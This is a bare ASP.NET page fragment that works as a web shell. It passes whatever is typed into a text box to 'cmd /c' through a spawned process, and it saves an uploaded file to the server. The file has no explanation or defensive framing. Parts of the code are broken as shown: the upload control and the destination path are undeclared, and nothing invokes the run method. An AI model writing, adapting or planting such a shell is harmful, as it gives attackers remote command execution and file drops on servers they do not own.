<%@ Page Language="C#" %>
<script runat="server">
void Run() {
 var launch = new System.Diagnostics.ProcessStartInfo("cmd", "/c " + this.command.Text);
 var process = new System.Diagnostics.Process();
 process.StartInfo = launch;
 process.Start();
 Incoming.PostedFile.SaveAs(destination);
}
</script>
<asp:TextBox ID="command" runat="server" />
